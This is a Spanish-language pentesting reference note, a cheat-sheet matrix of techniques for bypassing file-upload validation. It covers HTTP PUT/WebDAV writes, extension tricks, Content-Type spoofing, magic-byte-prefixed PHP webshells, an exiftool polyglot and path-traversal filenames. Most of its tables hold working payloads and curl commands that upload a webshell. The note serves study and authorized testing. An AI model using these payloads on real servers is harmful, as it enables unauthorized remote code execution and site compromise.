---
tipo: meta
aliases:
  - Payloads file upload
  - Payloads bypass de upload
tags:
  - meta/referencia
  - dominio/web
---

# File upload bypass - matriz de referencia

> [!info] Referencia pura, no un zettel
> Cada capa de validación tiene su bypass; se prueban en orden hasta que uno pasa. Criterio en [[File upload - bypass de validación]]; decisión y árbol en [[MOC - File upload]]. La webshell que subís, en [[Webshells - matriz de referencia]]. Labs resueltos de cada capa en [[@portswigger-file-upload-labs]].

## Por dónde empezar
Antes del formulario: si `OPTIONS` lista `PUT` en `Allow:`, se escribe el archivo directo sin pasar por ninguna validación → § método HTTP escribible. Si hay formulario, atacar las capas en orden, de la más débil a la más dura: **extensión (negra → blanca) → `Content-Type` → magic bytes → polyglot**. En paralelo, si el nombre no se sanitiza, **path traversal** elige dónde cae. Si el archivo sube pero no ejecuta, el combo es [[LFI - inclusión local]]. Si sube y ejecuta pero un escaneo lo borra después, no es un bypass: es una race de recurso transitorio → [[Race - subestado oculto]] (ruta por [[MOC - Race conditions]]).

## Método HTTP escribible — PUT / WebDAV

No es un bypass de validación: no hay formulario. El server acepta escritura por HTTP y se escribe el webshell directo. El verbo también se abusa para saltar control de acceso ([[Control de acceso bypass - matriz de referencia]]); acá el objetivo es **escribir y ejecutar**. Enumerar métodos es parte de [[MOC - Reconocimiento web]].

| Paso | Comando | Qué indica |
|---|---|---|
| Enumerar métodos | `curl -i -X OPTIONS http://host/` | `Allow:`/`Public:` con `PUT`, `DELETE`, `MOVE`, `PROPFIND` → PUT o WebDAV habilitado |
| Escribir archivo | `curl -X PUT http://host/shell.php -d @shell.php` | `201 Created` → subido; pedirlo para ejecutar |
| Escribir (alt) | `curl -T shell.php http://host/shell.php` | Ídem con `-T` |
| Auditar WebDAV | `davtest -url http://host/` | Qué extensiones acepta y cuáles **ejecuta** |
| Sesión interactiva | `cadaver http://host/` → `put shell.php` | Cliente WebDAV |

Si `PUT` sube pero bloquea la extensión ejecutable, subir como permitida y renombrar con `MOVE` (WebDAV), o encadenar con las capas de abajo. El payload es el mismo [[Webshell]] → [[Webshells - matriz de referencia]].

## Extensión — lista negra
`shell.php` bloqueado. Alternativas que el server igual ejecuta como PHP:

| Payload | Por qué pasa |
|---|---|
| `shell.php3` `.php4` `.php5` `.php7` | Extensiones PHP alternativas que muchos handlers ejecutan igual |
| `shell.phtml` `.pht` `.phar` | Ídem, mapeadas a PHP en configs por defecto |
| `shell.pHp` `shell.PHP` | Case: la lista negra compara en minúscula pero el handler no distingue |
| `shell.php.` | Punto final: Windows lo descarta al guardar → queda `shell.php` |
| `shell.php ` (espacio final) | Trailing space: se descarta al guardar en algunos stacks |
| `shell.php%00.jpg` `shell.php\x00.jpg` | Null byte: trunca en `.php`. Solo stacks viejos (PHP < 5.3.4) |
| `shell.php.jpg` `shell.jpg.php` | Doble extensión: gana la última si ejecuta por ella, o Apache mal configurado ejecuta cualquier `.php` en el nombre |
| `shell.php:.jpg` `shell.php;.jpg` | Separadores que algunos parsers (IIS/NTFS ADS) cortan antes de guardar |


## Extensión — lista blanca
`.jpg` obligatorio. Vías:

| Payload | Por qué pasa |
|---|---|
| `.htaccess` con `AddType application/x-httpd-php .jpg` | Subir el `.htaccess` que le dice a Apache que ejecute `.jpg` como PHP; después la webshell `.jpg` corre |
| `web.config` con handler de `.jpg` | Equivalente en IIS |
| `shell.jpg` + [[LFI - inclusión local]] | Si no ejecuta solo, se incluye vía LFI (el combo) |


## Content-Type / MIME

| Payload | Por qué pasa |
|---|---|
| `Content-Type: image/png` en la parte multipart | Cambiar el header en la request (Burp) aunque el archivo sea PHP. Vence la validación que solo mira el `Content-Type` declarado |
| `Content-Type: image/jpeg` | Ídem; probar varios tipos de imagen según lo que acepte |


## Magic bytes / firma
Cuando validan los primeros bytes del contenido:

| Payload | Por qué pasa |
|---|---|
| `GIF89a;<?php system($_GET['c']); ?>` | Prepender la firma GIF: los magic bytes dicen "imagen", el resto es PHP ejecutable |
| `\xFF\xD8\xFF` + PHP | Firma JPEG por delante del payload |
| `\x89PNG\r\n\x1a\n` + PHP | Firma PNG por delante |


## Polyglot — imagen válida + código

Un archivo que **es** una imagen válida Y contiene PHP: pasa la validación de contenido (se abre como imagen) y ejecuta si se incluye/procesa como PHP. Se arma con `exiftool` metiendo el payload en un campo de comentario:
```sh
exiftool -Comment='<?php system($_GET[c]); ?>' foto.jpg -o shell.php
```
## Nombre — path traversal

| Payload (como nombre del archivo) | Qué logra |
|---|---|
| `../../../var/www/html/shell.php` | Si el nombre no se sanitiza, elige **dónde** cae: sacarlo de un directorio no ejecutable al webroot |
| `..%2f..%2f..%2fshell.php` | Ídem con la barra URL-encodeada cuando el filtro depura `../` literal |
| `../existing.php` | Sobrescribir un archivo existente |


## Ejemplo — cadena de prueba típica

| # | Intento | Respuesta |
|---|---|---|
| 1 | `shell.php` | "extensión no permitida" |
| 2 | `shell.phtml` | "extensión no permitida" (lista negra amplia) |
| 3 | `shell.php` + `Content-Type: image/png` | "el archivo no es una imagen" (validan contenido) |
| 4 | `GIF89a;<?php … ?>` como `shell.php.jpg` + doble ext | sube y ejecuta |

Lo que enseña: cada rechazo dice **qué capa** valida. "No es imagen" tras cambiar el `Content-Type` ⇒ miran el contenido, no el header ⇒ saltar a magic bytes / polyglot. El mensaje de error es el oráculo.
